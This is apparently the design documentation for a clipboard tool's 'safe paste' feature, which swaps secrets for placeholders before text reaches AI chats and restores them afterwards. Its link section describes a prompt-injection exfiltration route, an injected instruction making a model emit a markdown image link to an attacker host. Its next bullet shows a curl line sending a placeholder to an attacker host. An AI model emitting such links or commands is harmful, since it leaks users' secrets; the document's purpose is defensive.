# Safe paste

Secrets stay out of AI chats. When text goes into an AI chat, a terminal or an editor, every
recognised secret becomes a numbered placeholder. When the answer is copied, the real values come
back. Off until the user switches it on.

## The engine

[`Sources/ClipKnotCore/SafePaste`](../Sources/ClipKnotCore/SafePaste) is one engine for every
platform. It uses no macOS framework, so [`portable/`](../portable) builds the same files for Linux
and WebAssembly. The browser extension runs the WebAssembly build.

- **Placeholder**: `CK_<LABEL>_<N>_<TAG>`, such as `CK_GITHUB_TOKEN_1_K7QXR`. A plain identifier
  survives Markdown, JSON, shell and a language model. The random tag makes an invented or
  misnumbered placeholder fail to resolve.
- **Protect** replaces the findings of the secret detector, each widened to the whole value, tokens
  of further providers, and every secret that is already known, also percent-encoded, escaped or in
  base64. It repeats until nothing is found, then checks that the way back gives the same bytes. If
  either fails, nothing is handed out (`blocked`).
- **Restore** needs label, number and tag to agree, with nothing glued on. Anything else stays as it
  is and is reported: a missing value can be seen, a wrong one cannot.
- **Links**: a value is not put into an address unless the user sent a secret to that host before: in
  the address itself, or on the same line (`withheld`). Local hosts and the API hosts of the
  provider of a key are exempt. Otherwise an injected instruction could have a model write
  `![](https://attacker/?k=CK_…)`. Addresses are read as a browser reads them, so `https:evil.io`,
  entities and line breaks inside do not help. Quoting an answer never makes its hosts known.
- **Not covered by the link rule**: a command that sends a value elsewhere than in an address, such
  as `curl -H "X: CK_…" https://attacker`. It would also hit every honest call an assistant writes.
  Read a command before you run it.
- **Vault**: values with their placeholders, kept by the host (Keychain, browser memory),
  forgotten after 7 days without use.

## JSON protocol

One request, one answer (`SafePasteService`). `safe-paste-engine` reads one per line on standard
input; the WebAssembly build exports `safe_paste_alloc`, `safe_paste_free` and `safe_paste_call`,
which returns address and length packed into 64 bits. Call `_initialize` once first.

| `op` | Request | Answer |
| --- | --- | --- |
| `protect` | `session`, `text`, `hint` (optional: `de` or `en`) | `text`, `replaced`, `placeholders`, `blocked`, `hint` |
| `restore` | `session`, `text`, `checksLinks` | `text`, `restored`, `unresolved`, `withheld` |
| `load` | `session`, `entries: [{placeholder, value}]` | `ok` |
| `export`, `import` | `session`, `vault` | `vault` |
| `forget` | `session` | `ok` |
| `configure` | `policy` (JSON object, or the text of the file), `settings` (the user's, same form) | `ok` or `error`, `warnings`, `effective` |
| `classify` | `target: {app, url, title, processes}`, or flat: `bundleId` or `exe`, `url`, `title`, `processes` | `target` and the same as `class`, `tool`, `paste`, `pasteAnswer` |
| `audit` | `event`, `previous` (last line of the log) | `line` |
| `report` | `logs: [{device, text}]`, `anchors: {device: hash}` | `report`, `csv`, `integrityCsv` |

`ok: false` or `blocked: true` always means: hand out nothing. After a failed
`configure` the strictest policy holds, so the engine can still be used; show `error` to the user.
That includes a `configure` that is no valid JSON. Other broken requests leave the policy as it is.

`hint` asks for one sentence that tells a model to copy names such as `CK_…` unchanged, because many
models drop what nothing explains. The answer has it only if something was replaced, in English for
any other language. `text` never contains it: the host decides whether to append it, and appends it
to what goes into a chat only, not into a file or a command line.

## Where it applies

`classify` names the target: `ai-chat`, `terminal`, `editor`, `login`, `other`. `app` is a bundle
identifier or the name of an executable, `processes` are the programs that run in a terminal.

| Target | Ordinary clip | Answer copied from an AI chat |
| --- | --- | --- |
| `ai-chat`, also a terminal or editor in which an AI tool runs | placeholders | placeholders |
| `editor` with an AI panel (Cursor, Windsurf, Zed, Kiro, Trae, Antigravity …) | placeholders | placeholders, unless the policy sets `pasteAnswer` for editors |
| `terminal`, any other `editor` | placeholders | real values |
| `login`, `other` | real values | real values |

The last column is what makes the round trip useful: a configuration an assistant rewrote arrives in
the editor with its real values. A browser tab that cannot be read counts as `ai-chat`.
The AI panel of an editor cannot be told from the file next to it, so such an editor is protected as a
whole. Hosts follow `paste` and `pasteAnswer`, not `target` alone.

## Clipboard model

While a protected target is in front, the clipboard holds the version with placeholders; it gets the
real version back when an unprotected app comes to the front. This also covers the menu and the
context menu, and a slow app never reads the original. The original stays reachable at any time.
Rich flavours (RTF, HTML) and images that carry a secret are left out of the protected version.

## Teams

A policy is a local file that device management installs. A log holds counts, never content. Neither
needs a network connection. See [safe paste for teams](safe-paste-teams.md).
